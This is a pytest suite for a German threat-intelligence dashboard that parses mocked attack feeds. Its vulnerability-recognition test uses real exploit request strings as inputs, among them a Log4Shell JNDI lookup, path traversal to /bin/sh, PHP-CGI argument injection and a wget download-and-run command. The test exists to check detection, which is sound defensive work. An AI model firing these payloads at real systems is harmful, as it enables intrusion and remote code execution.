"""Tests ohne Netz: alle Quellen sind nachgestellt.  Aufruf:  python -m pytest -q"""
import asyncio
import contextlib
import functools
import ipaddress
import json
import logging
import re
import shutil
import socket
import time
from datetime import date, datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import unquote

import httpx
import pytest
from starlette.testclient import TestClient

import app as a
import quellen as q
import sensor


class GeoErsatz:
    stand = 1_796_000_000

    def ort(self, ip):
        if ip.startswith("9.9."):
            return None
        return ("CH", "Zürich", 47.37, 8.54) if ip.startswith("5.") else ("RU", "Moskau", 55.75, 37.62)

    def netz(self, ip):
        return "Testnetz" if ip.startswith("5.") else ""

    def mitte(self, land):
        return (46.8, 8.23) if land == "CH" else None


SANS = {
    "sources": [{"ip": "5.1.1.1", "attacks": 427, "count": 970659, "firstseen": "2026-07-16", "lastseen": "2026-12-17"},
                {"ip": "192.168.1.5", "attacks": 1, "count": 1, "firstseen": "2026-07-16", "lastseen": "2026-12-17"}],
    "topports": {"0": {"rank": 2, "targetport": "22", "records": "50", "targets": "3", "sources": "4"},
                 "1": {"rank": 1, "targetport": 23, "records": 90, "targets": 5, "sources": 6},
                 "date": "2026-12-17", "limit": "20"},
    "dailysummary": [{"date": "2026-12-16", "records": "17", "sources": 1, "targets": 1},
                     {"date": "2099-01-01", "records": 3, "sources": 1, "targets": 1}],
    "infocon": {"status": "green"},
}
KEV = {"vulnerabilities": [{"cveID": f"CVE-2026-{1000 + i}", "vendorProject": "Firma", "product": "Ding",
                            "vulnerabilityName": "Lücke", "dateAdded": f"2026-{1 + i % 12:02d}-10",
                            "knownRansomwareCampaignUse": "Known" if i == 11 else "Unknown"} for i in range(120)]}
TRENDS = {"updated": "2026-12-18T22:13:14.351522", "domains": [["x.example", "2026-12-18", 3]], "ports": [],
          "urls": [["/(X(A))/:%E2%80%9D,1)%E2%80%A8r.Write(%E2%80%9CNEMESIIS-RCE:%E2%80%9D%26%E2%80%9C27077d7aa1", "2026-12-18", 5],
                   ["/(X(A))/:%E2%80%9D,1)%E2%80%A8r.Write(%E2%80%9CNEMESIIS-RCE:%E2%80%9D%26%E2%80%9C41200d2bb9", "2026-12-18", 3],
                   ["/.env", "2026-12-18", 2], ["kaputt"]],
          "ssh": [["smartclass", "2026-12-18", 151], ["\x1b[31mrot", "2026-12-18", 1]]}


def sichtung(nr, cve, quelle, inhalt=""):
    return {"uuid": str(nr), "type": "exploited" if nr != 7 else "seen", "source": quelle, "content": inhalt,
            "vulnerability": cve, "creation_timestamp": "2026-12-18T10:00:00+00:00", "author": {"login": "x"}}


SHADOW = "The Shadowserver (honeypot/exploited-vulnerabilities) - ({})"
CIRCL = [  # neuste zuerst, wie bei CIRCL
    sichtung(1, "CVE-2021-44228", SHADOW.format("2026-12-18")), sichtung(2, "CVE-2021-44228", SHADOW.format("2026-12-17")),
    sichtung(3, "cve-2024-4577", "OffSeq Mirage (cves-7d) - (2026-12-18)",
             "PHP-CGI &amp; Co\nAttempts: 675, distinct source IPs: 78 (from 2026-12-11 to 2026-12-18)\nOffSeq Mirage Feed, TLP:CLEAR"),
    sichtung(4, "CVE-2024-4577", "OffSeq Mirage (cves-7d) - (2026-12-11)", "alt\nAttempts: 1, distinct source IPs: 1"),
    sichtung(5, "CVE-2026-1000", "KEV-catalog automation"),           # Katalog, keine eigene Beobachtung
    sichtung(6, "GHSA-abcd-efgh-ijkl", SHADOW.format("2026-12-18")),  # keine CVE
    sichtung(7, "CVE-2020-0001", SHADOW.format("2026-12-18")),         # nur «gesehen»
    sichtung(8, "CVE-2025-55182", "OffSeq Mirage (cves-7d) - (2026-12-18)",
             "KRVTZ-NET IDS alerts for 2026-12-18\nAttempts: 373, distinct source IPs: 127"),
]
TOKEN = "TEST_token-" + "a1" * 12  # erfunden, nur für die Tests
RADAR = {
    "ziele": {"success": True, "result": {"top_0": [{"targetCountryAlpha2": "US", "targetCountryName": "x", "value": "35.5"},
                                                    {"targetCountryAlpha2": "CH", "value": "2.25"},
                                                    {"targetCountryAlpha2": "XX1", "value": "1"}]}},
    "herkunft": {"success": True, "result": {"top_0": [{"originCountryAlpha2": "DE", "targetCountryAlpha2": "CH", "value": "40"},
                                                       {"originCountryAlpha2": "US", "targetCountryAlpha2": "CH", "value": "30"},
                                                       {"originCountryAlpha2": "CN", "targetCountryAlpha2": "FR", "value": "20"}]}},
}


class Netz:
    """Nachgestellte Gegenstellen. `kaputt` = {Teil der Adresse: Antwort oder Ausnahme}."""

    def __init__(self):
        self.kaputt, self.anfragen = {}, []
        self.listen = {"all": [f"5.2.{i % 200}.{i // 200 + 1}" for i in range(1500)]
                       + [f"80.1.1.{i}" for i in range(256)] + ["9.9.9.9"],  # ein ganzer Block, eine IP ohne Ort
                       "ssh": ["5.2.0.1", "5.2.0.2"], "mail": ["5.2.0.2", "5.2.0.3"], "apache": ["5.2.0.3"],
                       "strongips": ["5.2.0.1"]}
        self.neu = {"": ["5.3.0.1", "7.7.7.7", "5.2.0.1"], "ssh": ["5.3.0.1"]}
        jetzt = time.time()
        self.dataplane = {  # je über 100 Einträge, die ersten 10 jünger als 2 Stunden; dazu Abfall, der wegfallen muss
            "telnetlogin": [(f"5.4.0.{i}", jetzt - (600 if i <= 10 else 5 * 3600)) for i in range(1, 121)]
            + [("5.4.9.9", jetzt - 3 * 86400), ("10.0.0.1", jetzt - 600)],
            "sshpwauth": [(f"5.4.1.{i}", jetzt - (600 if i <= 10 else 5 * 3600)) for i in range(1, 111)] + [("5.2.0.1", jetzt - 600)],
        }

        def meldung(nr, art, wort="", land="US", lat=37.75):
            return {"id": f"m{nr}", "analyzerType": art, "country": land, "countryName": "x", "targetCountry": "DE",
                    "sourceLat": lat, "sourceLng": -97.82, "destLat": 50.11, "destLng": 8.68, "requestString": wort,
                    "clientDomain": False, "dateCreated": (datetime.now(timezone.utc) - timedelta(seconds=70)).strftime("%Y-%m-%dT%H:%M:%S.000")}
        self.tacho = {
            "0": [meldung(1, "VoIP", "Attack on 5060/udp"), meldung(2, "Remote Administration", "Username: chef@example.com Password: geheim"),
                  meldung(3, "Web", "/cgi-bin/luci"), meldung(4, "Industrial Control")],
            "1": [meldung(3, "Web", "/cgi-bin/luci"), meldung(4, "Industrial Control"), meldung(5, "Database"),
                  meldung(6, "Unbekannt"), meldung(7, "VoIP", land="Unknown", lat=50.73)],  # Unknown = Bonn: fällt weg
        }
        self.opfer = [("CH", 2), ("CH", 10), ("US", 5), ("", 3), ("US", 40)]  # Land, vor wie vielen Tagen veröffentlicht

    def __call__(self, request):
        url, wirt = str(request.url), request.url.host
        self.anfragen.append((url, dict(request.headers)))
        for teil, antwort in self.kaputt.items():
            if teil in url:
                if isinstance(antwort, Exception):
                    raise antwort
                return antwort
        if wirt == "api.blocklist.de":
            return httpx.Response(200, text="\n".join(self.neu.get(request.url.params.get("service", ""), [])))
        if wirt == "lists.blocklist.de":
            name = url.rsplit("/", 1)[1][:-4]
            if request.headers.get("if-none-match") == f'"{name}"':
                return httpx.Response(304)
            return httpx.Response(200, text="\n".join(self.listen.get(name, [])), headers={"etag": f'"{name}"'})
        if wirt == "api.sicherheitstacho.eu":
            if "retrieveAlertStats" in url:
                return httpx.Response(200, json={"AlertsLast24Hours": 118541213, "AlertsLastHour": 4523138, "AlertsLastMinute": 65604})
            return httpx.Response(200, json={"alerts": self.tacho[request.url.params["ci"]]})
        if wirt == "dataplane.org":
            name = url.rsplit("/", 1)[1][:-4]
            if request.headers.get("if-none-match") == f'"{name}"':
                return httpx.Response(304)
            zeilen = ["# ASN | ASname | ipaddr | lastseen | category"] + [
                f"174 | COGENT-174 - Cogent | {ip} | {datetime.fromtimestamp(t, timezone.utc):%Y-%m-%d %H:%M:%S} | {name}"
                for ip, t in self.dataplane[name]]
            return httpx.Response(200, text="\n".join(zeilen), headers={"etag": f'"{name}"'})
        if wirt == "isc.sans.edu" and request.url.path == "/feeds/trends.json":
            return httpx.Response(200, json=TRENDS)
        if wirt == "isc.sans.edu":
            return httpx.Response(200, json=SANS[url.split("/api/")[1].split("/")[0].split("?")[0]])
        if wirt == "api.first.org":
            cves = request.url.params["cve"].split(",")
            return httpx.Response(200, json={"status": "OK", "total": len(cves), "data": [
                {"cve": c, "epss": "0.94358" if c == "CVE-2021-44228" else "0.1", "percentile": "0.99961" if c == "CVE-2021-44228" else "0.5",
                 "date": "2026-12-19"} for c in cves if c != "CVE-2016-20016"]})  # die kennt EPSS nicht
        if wirt == "vulnerability.circl.lu":
            seite = int(request.url.params["page"])
            return httpx.Response(200, json={"metadata": {"count": 1500, "page": seite, "per_page": 1000}, "data": CIRCL if seite == 1 else []})
        if wirt == "api.ransomware.live":
            jahr, monat = map(int, url.rsplit("/", 2)[1:])
            zeilen = []
            for i, (land, tage) in enumerate(self.opfer):
                wann = datetime.now(timezone.utc) - timedelta(days=tage)
                if (wann.year, wann.month) == (jahr, monat):
                    zeilen.append({"victim": f"Opfer {i} AG", "country": land, "discovered": wann.isoformat(),
                                   "description": "vertraulich", "group": "gruppe", "domain": f"opfer{i}.example"})
            return httpx.Response(200, json=zeilen)
        if wirt == "api.cloudflare.com":
            if request.headers.get("authorization") != f"Bearer {TOKEN}":
                return httpx.Response(403, json={"success": False, "errors": [{"code": 10000, "message": "Authentication error"}]})
            return httpx.Response(200, json=RADAR["ziele" if "locations/target" in url else "herkunft"])
        return httpx.Response(200, json=KEV)


@pytest.fixture
def netz(monkeypatch):
    async def sofort(_):
        return None
    monkeypatch.setattr(a.asyncio, "sleep", sofort)
    return Netz()


def lauf(netz, was):
    async def innen():
        async with httpx.AsyncClient(transport=httpx.MockTransport(netz), headers={"User-Agent": a.AGENT}) as c:
            return await was(c)
    return asyncio.run(innen())


def inhalt(lage):
    lage.neu()
    return json.loads(lage.antwort.roh)


# ---------- Antworten lesen ----------

def test_ips_nur_gueltige_und_oeffentliche():
    assert q.lies_ips(b"1.1.1.1\n192.168.0.1\n\nkeks\n1.1.1.1\n2a02:1210::1\n") == ["1.1.1.1", "2a02:1210::1"]
    assert q.lies_ips(b"") == []


def test_ips_fehlerseite_und_zu_kurze_liste_sind_fehler():
    with pytest.raises(ValueError):
        q.lies_ips(b"<h3>ERROR:</h3> Please use for service only")
    with pytest.raises(ValueError):
        q.lies_ips(b"1.1.1.1", mindestens=1000)


def test_sans_und_kev():
    assert q.lies_ports(json.dumps(SANS["topports"])) == [[23, 90, 6, 5], [22, 50, 4, 3]]
    assert q.lies_scanner(json.dumps(SANS["sources"])) == [
        {"ip": "5.1.1.1", "ziele": 427, "meldungen": 970659, "seit": "2026-07-16"}]
    assert q.lies_verlauf(json.dumps(SANS["dailysummary"]), date(2026, 12, 17)) == [["2026-12-16", 17]]
    k = q.lies_kev(json.dumps(KEV), date(2026, 12, 17), 3)
    assert (k["gesamt"], k["neu30"], len(k["liste"])) == (120, 10, 3)
    assert k["liste"][0]["seit"] == "2026-12-10"
    with pytest.raises(ValueError):
        q.lies_warnstufe(b'{"status":"lila"}')


def test_klasse_zaehlt_jede_ip_einmal():
    assert q.klasse(q.BIT["ssh"] | q.BIT["mail"]) == 0
    assert q.klasse(q.BIT["mail"] | q.BIT["apache"]) == 2
    assert q.klasse(q.BIT["imap"]) == 1
    assert q.klasse(0) == q.klasse(q.DAUERND) == 3


def test_tacho_ohne_unbekannte_und_ohne_zugangsdaten():
    roh = json.dumps({"alerts": Netz().tacho["0"] + Netz().tacho["1"] + [{"id": "kaputt"}]}).encode()
    m = q.lies_tacho(roh)
    assert [e["id"] for e in m] == ["m1", "m2", "m3", "m4", "m3", "m4", "m5", "m6"]  # m7 (Unknown, Bonn) und kaputt fehlen
    texte = [e["text"] for e in m]
    assert texte[:4] == ["Telefonie (SIP), Port 5060/udp", "Fernzugriff, Login versucht", "Webseite, /cgi-bin/luci", "Industrieanlage"]
    assert texte[7] == "ohne Einordnung" and not any("chef" in x or "geheim" in x for x in texte)
    assert m[0]["von"] == [37.75, -97.82, "US"] and m[0]["nach"] == [50.11, 8.68, "DE"] and m[0]["klasse"] == 0
    assert abs(m[0]["zeit"] - (time.time() - 70)) < 5  # Zeit ohne Zone ist UTC
    assert q.lies_tacho_zahlen(b'{"AlertsLastMinute":5,"AlertsLastHour":6,"AlertsLast24Hours":7}') == {"minute": 5, "stunde": 6, "tag": 7}
    with pytest.raises(ValueError):
        q.lies_tacho(b'{"alerts": "nein"}')


def test_dataplane_neuster_zeitpunkt_je_adresse():
    roh = b"# Kopf\n1 | X | 5.1.1.1 | 2026-12-17 10:00:00 | telnetlogin\n1 | X | 5.1.1.1 | 2026-12-17 12:00:00 | telnetlogin\n" \
          b"1 | X | 192.168.1.1 | 2026-12-17 12:00:00 | telnetlogin\nkaputt | 5.1.1.2\n1 | X | 5.1.1.3 | gestern | telnetlogin\n"
    assert q.lies_dataplane(roh, 1) == {"5.1.1.1": int(datetime(2026, 12, 17, 12, tzinfo=timezone.utc).timestamp())}
    with pytest.raises(ValueError):
        q.lies_dataplane(roh)  # weniger als 100 Einträge: eher eine Fehlerseite als eine echte Liste


@pytest.mark.parametrize("anfrage,erwartet", [
    ("/cgi-bin/luci/;stok=/locale?form=country&operation=write", "CVE-2023-1389"),
    ("GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1", "CVE-2017-9841"),
    ("/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", "CVE-2021-41773"),
    ("/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/sh", "CVE-2021-42013"),  # doppelt verpackt: die neuere Lücke
    ("GET / HTTP/1.1\nHost: a\nUser-Agent: ${jndi:ldap://1.2.3.4/a}", "CVE-2021-44228"),
    ("/?x=%24%7Bjndi:ldap://1.2.3.4/a%7D", "CVE-2021-44228"),  # verpackt
    ("/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "CVE-2024-4577"),
    ("/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "CVE-2012-1823"),
    ("GET /shell?cd+/tmp;wget+http://x/m HTTP/1.1", "CVE-2016-20016"),
    ("/SDK/webLanguage", "CVE-2021-36260"),
    ("/.env", None), ("/wp-login.php", None),
])
def test_luecken_erkennen(anfrage, erwartet):
    treffer = q.luecke_erkennen(anfrage)
    assert treffer and treffer[0] == erwartet and treffer[1]
    assert erwartet is None or erwartet in q.MUSTER_NAMEN


def test_luecken_nicht_erfinden():
    for anfrage in ("/cgi-bin/luci", "/", "/index.html", "/bin/shell?x", "/.envelope", "GET /favicon.ico HTTP/1.1", "", None, 5):
        assert q.luecke_erkennen(anfrage) is None, anfrage
    assert all(q.CVE.fullmatch(cve) for cve in q.MUSTER_NAMEN)


def test_tacho_art_und_luecke():
    roh = json.dumps({"alerts": [{**Netz().tacho["0"][2], "requestString": "/cgi-bin/luci/;stok=/locale?form=country"},
                                 {**Netz().tacho["0"][1], "id": "m9"}]}).encode()
    web, login = q.lies_tacho(roh)
    assert web["art"] == "Webseite" and web["luecke"] == ["CVE-2023-1389", "TP-Link Archer AX21"]
    assert login["art"] == "Fernzugriff" and login["luecke"] is None and "geheim" not in json.dumps(login)


def test_kev_katalog_zum_nachschlagen():
    k = q.lies_kev(json.dumps(KEV), date(2026, 12, 17), 3)
    assert len(k["katalog"]) == 120 and k["katalog"]["CVE-2026-1011"] == ["Firma Ding", "2026-12-10", 1]
    assert q.lies_kev(json.dumps({"vulnerabilities": [{**v, "vendorProject": "PHP", "product": "PHP-CGI"} for v in KEV["vulnerabilities"]]}),
                      date(2026, 12, 17))["katalog"]["CVE-2026-1000"][0] == "PHP-CGI"  # kein «PHP PHP-CGI»


def test_epss():
    roh = json.dumps({"status": "OK", "data": [{"cve": "cve-2021-44228", "epss": "0.94358", "percentile": "0.99961"},
                                               {"cve": "CVE-2020-1", "epss": "0.5", "percentile": "0.5"},
                                               {"cve": "CVE-2020-12345", "epss": "7", "percentile": "0.5"}, {"cve": "x"}]})
    assert q.lies_epss(roh) == {"CVE-2021-44228": [0.9436, 0.9996]}
    with pytest.raises(ValueError):
        q.lies_epss(b'{"status": "error", "data": []}')


def test_sichtungen_nur_honeypots():
    s = q.lies_sichtungen(CIRCL)
    assert s == [["CVE-2024-4577", 0, 675, 78, "PHP-CGI & Co"],     # gezählte Versuche zuerst, neuste Meldung gilt
                 ["CVE-2025-55182", 0, 373, 127, ""],                # Name aus einer Sammelmeldung: weg
                 ["CVE-2021-44228", 2, 0, 0, ""]]                    # 2 Tage bei Shadowserver
    with pytest.raises(ValueError):
        q.lies_sichtungen([])


def test_trends_zusammengefasst():
    t = q.lies_trends(json.dumps(TRENDS))
    assert t["stand"] == "2026-12-18"
    assert t["pfade"] == [["/(X(A))/: ,1) r.Write( NEMESIIS-RCE: & …", 8, 2], ["/.env", 2, 1]]
    assert t["ssh"] == [["smartclass", 151], ["[31mrot", 1]]
    with pytest.raises(ValueError):
        q.lies_trends(b'{"urls": [], "ssh": []}')


def test_ransomware_nur_land_und_datum():
    jetzt = datetime(2026, 12, 19, 12, tzinfo=timezone.utc).timestamp()
    roh = json.dumps([{"victim": "Geheim AG", "country": "CH", "discovered": "2026-12-18T10:23:45.123456+00:00", "description": "intern"},
                      {"victim": "Weit AG", "country": "", "discovered": "2026-12-01 08:00:00"},
                      {"victim": "Alt AG", "country": "DE", "discovered": "2026-10-01T00:00:00+00:00"},
                      {"victim": "Kaputt AG", "country": "CH", "discovered": "gestern"}])
    paare = q.lies_ransomware(roh)
    assert len(paare) == 3 and "AG" not in repr(paare)
    assert q.ransomware_zaehlen(paare, jetzt) == {"tage": 30, "gesamt": 2, "ohne_land": 1, "laender": {"CH": 1}}
    assert q.ransomware_monate(jetzt) == [(2026, 11), (2026, 12)]
    assert q.ransomware_monate(datetime(2026, 3, 1, tzinfo=timezone.utc).timestamp()) == [(2026, 1), (2026, 2), (2026, 3)]


def test_radar_lesen():
    assert q.lies_radar(json.dumps(RADAR["ziele"]), "targetCountryAlpha2") == [["US", 35.5], ["CH", 2.25]]
    assert q.lies_radar(json.dumps(RADAR["herkunft"]), "originCountryAlpha2", "CH") == [["DE", 40.0], ["US", 30.0]]
    with pytest.raises(ValueError):
        q.lies_radar(b'{"success": false, "errors": []}', "targetCountryAlpha2")


# ---------- Abrufe ----------

def test_live_verteilt_meldungen_im_fenster(netz):
    lage = a.Lage(GeoErsatz())
    jetzt = time.time()
    lauf(netz, lage.hole_live)
    live = inhalt(lage)["live"]
    assert {e[8] for e in live} == {"5.3.0.1", "7.7.7.7", "5.2.0.1"}
    assert all(jetzt - 3601 <= e[0] <= jetzt + 1 for e in live)
    assert len({e[0] for e in live}) == 3  # nicht alle auf denselben Zeitpunkt
    assert next(e for e in live if e[8] == "5.3.0.1")[7] == 0  # SSH
    lauf(netz, lage.hole_live)  # zweiter Abruf fragt nur noch ab dem letzten Mal
    assert int(netz.anfragen[-1][0].split("time=")[1].split("&")[0]) >= int(jetzt)


def test_listen_bloecke_zaehlen_nicht_als_angreifer(netz):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    d = inhalt(lage)
    assert d["gesamt"] == 1500 and d["dauernd"] == 1
    assert d["bloecke"] == [1, 256]  # 80.1.1.0/24 ist komplett gelistet: ausgewiesen, aber nicht mitgezählt
    assert d["gesperrt"] == [["RU", 1, 256]]
    ru = lage.land("RU")
    assert ru["gesperrt"] == [["80.1.1.0/24", "", 256]] and ru["gesperrt_gesamt"] == [1, 256] and sum(ru["klassen"]) == 0
    assert sum(sum(l[1:]) for l in d["laender"]) == d["gesamt"] == sum(sum(o[4:]) for o in d["orte"])


def test_listen_unveraendert_behaelt_daten(netz):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    vorher = inhalt(lage)
    lauf(netz, lage.hole_listen)
    assert inhalt(lage) == vorher
    assert netz.anfragen[-1][1]["if-none-match"] == '"strongips"'


def test_land_einzelheiten(netz):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    lauf(netz, lage.hole_sans)
    d = lage.land("CH")
    assert d["arten"]["ssh"] == 2 and d["orte"] == [["Zürich", sum(d["klassen"])]] and d["scanner_gesamt"] == 1
    assert lage.land("XX") is None


def test_sans_nach_mitternacht_gilt_die_scannerliste_von_gestern(netz):
    """Kurz nach Mitternacht (UTC) liefert SANS für den neuen Tag noch []. Das ist kein Fehler: dann gilt die Liste von gestern."""
    normal = a.Lage(GeoErsatz())
    lauf(netz, normal.hole_sans)
    netz.kaputt["sources/attacks/100?json"] = httpx.Response(200, json=[])
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_sans)
    gestern = datetime.now(timezone.utc).date() - timedelta(days=1)
    heute_leer, dann_gestern = (u for u, _ in netz.anfragen[-6:-4])  # danach Ports, Verlauf, Warnstufe, Trends
    assert heute_leer.endswith("/api/sources/attacks/100?json") and dann_gestern.endswith(f"/api/sources/attacks/100/{gestern}?json")
    assert lage.sans["scanner"] == normal.sans["scanner"] != []
    assert lage.sans["ports"] == normal.sans["ports"]


def test_sans_ports_von_gestern_wenn_der_tag_noch_fehlt(netz):
    """Für den laufenden Tag liefert SANS mitunter bis in den Abend nur {"date": …, "limit": 20}: dann gelten die Ports von gestern."""
    normal = a.Lage(GeoErsatz())
    lauf(netz, normal.hole_sans)
    heute = datetime.now(timezone.utc).date()
    gestern = heute - timedelta(days=1)
    assert inhalt(normal)["ports_tag"] == str(heute)
    netz.kaputt["topports/records/20?json"] = httpx.Response(200, json={"date": str(heute), "limit": 20})
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_sans)
    d = inhalt(lage)
    assert d["ports"] == inhalt(normal)["ports"] != [] and d["ports_tag"] == str(gestern)
    assert any(u.endswith(f"/api/topports/records/20/{gestern}?json") for u, _ in netz.anfragen)


def test_sans_ein_fehlender_teil_kippt_den_rest_nicht(netz, monkeypatch):
    """Fehlen die Ports ganz, bleibt dort der alte Stand, Verlauf und Warnstufe kommen trotzdem, und die Quelle gilt nicht
    als gestört: Neu gefragt wird erst in einer Stunde, öfter möchte SANS nicht gefragt werden."""
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_sans)
    alt = inhalt(lage)
    lage.sans["verlauf"] = lage.sans["warnstufe"] = None
    netz.kaputt["topports"] = httpx.Response(200, json={"limit": 20})
    pausen = []

    async def pause(s):
        pausen.append(s)
        if s >= 60:
            raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    with pytest.raises(asyncio.CancelledError):
        lauf(netz, lambda c: lage.betreibe(lage.q_sans, lage.hole_sans, c))
    d = inhalt(lage)
    assert (d["ports"], d["ports_tag"]) == (alt["ports"], alt["ports_tag"])
    assert (d["verlauf"], d["warnstufe"]) == (alt["verlauf"], alt["warnstufe"]) != (None, None)
    assert next(x for x in d["quellen"] if x["name"] == "SANS ISC")["fehler"] is None
    assert pausen[-1] >= 3600


def test_sans_bremst_mitten_im_abruf(netz, monkeypatch):
    """Bremst SANS bei einem der Teile (429), hört der Abruf sofort auf, und die ganze Quelle wartet."""
    lage = a.Lage(GeoErsatz())
    netz.kaputt["infocon"] = httpx.Response(429, headers={"retry-after": "1200"})
    pausen = []

    async def pause(s):
        pausen.append(s)
        if s >= 60:
            raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    with pytest.raises(asyncio.CancelledError):
        lauf(netz, lambda c: lage.betreibe(lage.q_sans, lage.hole_sans, c))
    assert next(x for x in inhalt(lage)["quellen"] if x["name"] == "SANS ISC")["fehler"] == "bremst uns gerade"
    assert pausen[-1] >= 1200 and not any("feeds/trends" in u for u, _ in netz.anfragen)


@pytest.mark.parametrize("stoerung,text", [
    (httpx.Response(500), "Fehler HTTP 500"),
    (httpx.Response(429, headers={"retry-after": "1200"}), "bremst uns gerade"),
    (httpx.ConnectError("weg"), "nicht erreichbar"),
    (httpx.ReadTimeout("lahm"), "antwortet nicht"),
    (httpx.Response(200, text="<html>Wartung</html>"), "liefert unlesbare Daten"),
])
def test_ausfall_behaelt_alte_daten_und_meldet_sich(netz, monkeypatch, stoerung, text):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_sans)
    alt = inhalt(lage)["ports"]
    netz.kaputt["isc.sans.edu"] = stoerung
    pausen = []

    async def pause(s):
        pausen.append(s)
        raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    with pytest.raises(asyncio.CancelledError):
        lauf(netz, lambda c: lage.betreibe(lage.q_sans, lage.hole_sans, c))
    d = inhalt(lage)
    assert d["ports"] == alt and next(x for x in d["quellen"] if x["name"] == "SANS ISC")["fehler"] == text
    gebremst = text.startswith("bremst")
    assert pausen[0] >= (1200 if gebremst else 60)
    assert (lage.q_sans.ab > time.time() + 1100) == gebremst  # nur dann muss auch ein Neustart warten


def test_unlesbare_liste_gilt_danach_nicht_als_unveraendert(netz, monkeypatch):
    lage = a.Lage(GeoErsatz())
    netz.kaputt["lists/all"] = httpx.Response(200, text="", headers={"etag": '"all"'})  # leer, aber mit gültigem ETag

    async def pause(s):
        if s >= 60:
            raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    for erwartet in ("liefert unlesbare Daten", None):
        with pytest.raises(asyncio.CancelledError):
            lauf(netz, lambda c: lage.betreibe(lage.q_listen, lage.hole_listen, c))
        assert lage.q_listen.fehler == erwartet
        netz.kaputt.clear()
        lage.q_listen.ab = 0
    assert inhalt(lage)["gesamt"] == 1500


def test_tacho_strom_ohne_doppelte_gleichmaessig_verteilt(netz):
    lage = a.Lage(GeoErsatz())
    vorher = time.time()
    lauf(netz, lage.hole_tacho)
    assert [e[0] for e in lage.strom] == [1, 2, 3, 4, 5, 6] and lage.nr == 6
    assert {e[1] for e in lage.strom} == {"t"} and lage.zahlen == {"minute": 65604, "stunde": 4523138, "tag": 118541213}
    spiel = [e[3] for e in lage.strom]
    assert spiel == sorted(spiel) and vorher - 1 <= spiel[0] and spiel[-1] <= time.time() + a.TACHO_ALLE
    assert len(set(spiel)) == 6  # über den Abstand bis zum nächsten Abruf verteilt, nicht alle auf einmal
    e = lage.strom[0]
    assert e[4:7] == [37.75, -97.82, "US"] and e[8:11] == [50.11, 8.68, "DE"] and e[14] == ""  # keine IP von der Telekom
    assert e[15:] == ["Telefonie (SIP)", None, 0] and [x[15] for x in lage.strom][4:] == ["Datenbank", "ohne Einordnung"]
    lauf(netz, lage.hole_tacho)  # dieselben Meldungen noch einmal: nichts Neues
    assert lage.nr == 6
    assert lage.land("US")["telekom"] == [6, 0] and lage.land("DE")["telekom"] == [0, 6]


def test_tagesverlauf_mit_luecken():
    lage = a.Lage(GeoErsatz())
    assert inhalt(lage)["tagesverlauf"] is None
    t0 = 1_800_000_000 // 300 * 300
    lage.tag_merken(100, t0 + 10)
    lage.tag_merken(200, t0 + 100)   # gleiches Fach: Durchschnitt
    lage.tag_merken(50, t0 + 600)    # ein Fach übersprungen: dort ist nichts gemessen
    lage.tag_merken(999, t0 + 10)    # Uhr zurück: nicht einsortieren
    v = lage.tagesverlauf()
    assert v["bis"] == t0 + 600 and v["schritt"] == 300 and len(v["werte"]) == 288
    assert v["werte"][-3:] == [150, None, 50] and v["werte"][0] is None
    lage.tag_merken(70, t0 + 600 + 86400)  # einen Tag später: alles Alte fällt weg
    assert lage.tag == [[t0 + 600 + 86400, 70, 1]] and lage.tagesverlauf()["werte"][:-1] == [None] * 287


def test_tagesverlauf_aus_der_telekom(netz):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_tacho)  # niemand schaut zu: die Gesamtzahlen kommen bei jedem Abruf
    assert inhalt(lage)["tagesverlauf"]["werte"][-1] == 65604
    lage.gefragt = time.time()  # jetzt schaut jemand zu: nur noch jeder vierte Abruf fragt die Zahlen
    vorher = len(netz.anfragen)
    lauf(netz, lage.hole_tacho)
    assert len(netz.anfragen) - vorher == 2


def test_tacho_ohne_zuschauer_nur_alle_5_minuten(netz):
    lage = a.Lage(GeoErsatz())
    lage.q_tacho.ok = int(time.time()) - 60
    assert lauf(netz, lage.hole_tacho) is False and netz.anfragen == []
    lage.gefragt = time.time()  # jemand schaut zu
    lauf(netz, lage.hole_tacho)
    assert lage.nr == 6


def test_dataplane_zaehlt_mit_und_liefert_meldungen(netz):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    lauf(netz, lage.hole_dataplane)
    d = inhalt(lage)
    assert d["gesamt"] == 1500 + 120 + 110  # 5.2.0.1 kennt blocklist.de schon; 5.4.9.9 ist älter als 48 Stunden
    assert lage.land("CH")["arten"]["telnet"] == 120
    live = d["live"]
    assert len(live) == 21 and all(e[0] >= time.time() - 2 * 3600 for e in live)
    assert next(e for e in live if e[8] == "5.4.0.1")[7] == 0
    assert next(e for e in live if e[8] == "5.2.0.1")[6] & q.DAUERND  # was blocklist.de über die Adresse weiss, bleibt
    lauf(netz, lage.hole_dataplane)  # unverändert (ETag)
    assert inhalt(lage)["gesamt"] == d["gesamt"] and netz.anfragen[-1][1]["if-none-match"] == '"sshpwauth"'


def test_fehler_loescht_nur_die_etags_der_eigenen_quelle(netz, monkeypatch):
    lage = a.Lage(GeoErsatz())
    lauf(netz, lage.hole_listen)
    lauf(netz, lage.hole_dataplane)
    netz.kaputt["dataplane.org"] = httpx.Response(500)

    async def pause(s):
        if s >= 60:
            raise asyncio.CancelledError
    monkeypatch.setattr(a.asyncio, "sleep", pause)
    with pytest.raises(asyncio.CancelledError):
        lauf(netz, lambda c: lage.betreibe(lage.q_dataplane, lage.hole_dataplane, c))
    assert lage.q_dataplane.fehler == "Fehler HTTP 500"
    assert not any("dataplane" in u for u in lage.etags) and any("blocklist" in u for u in lage.etags)
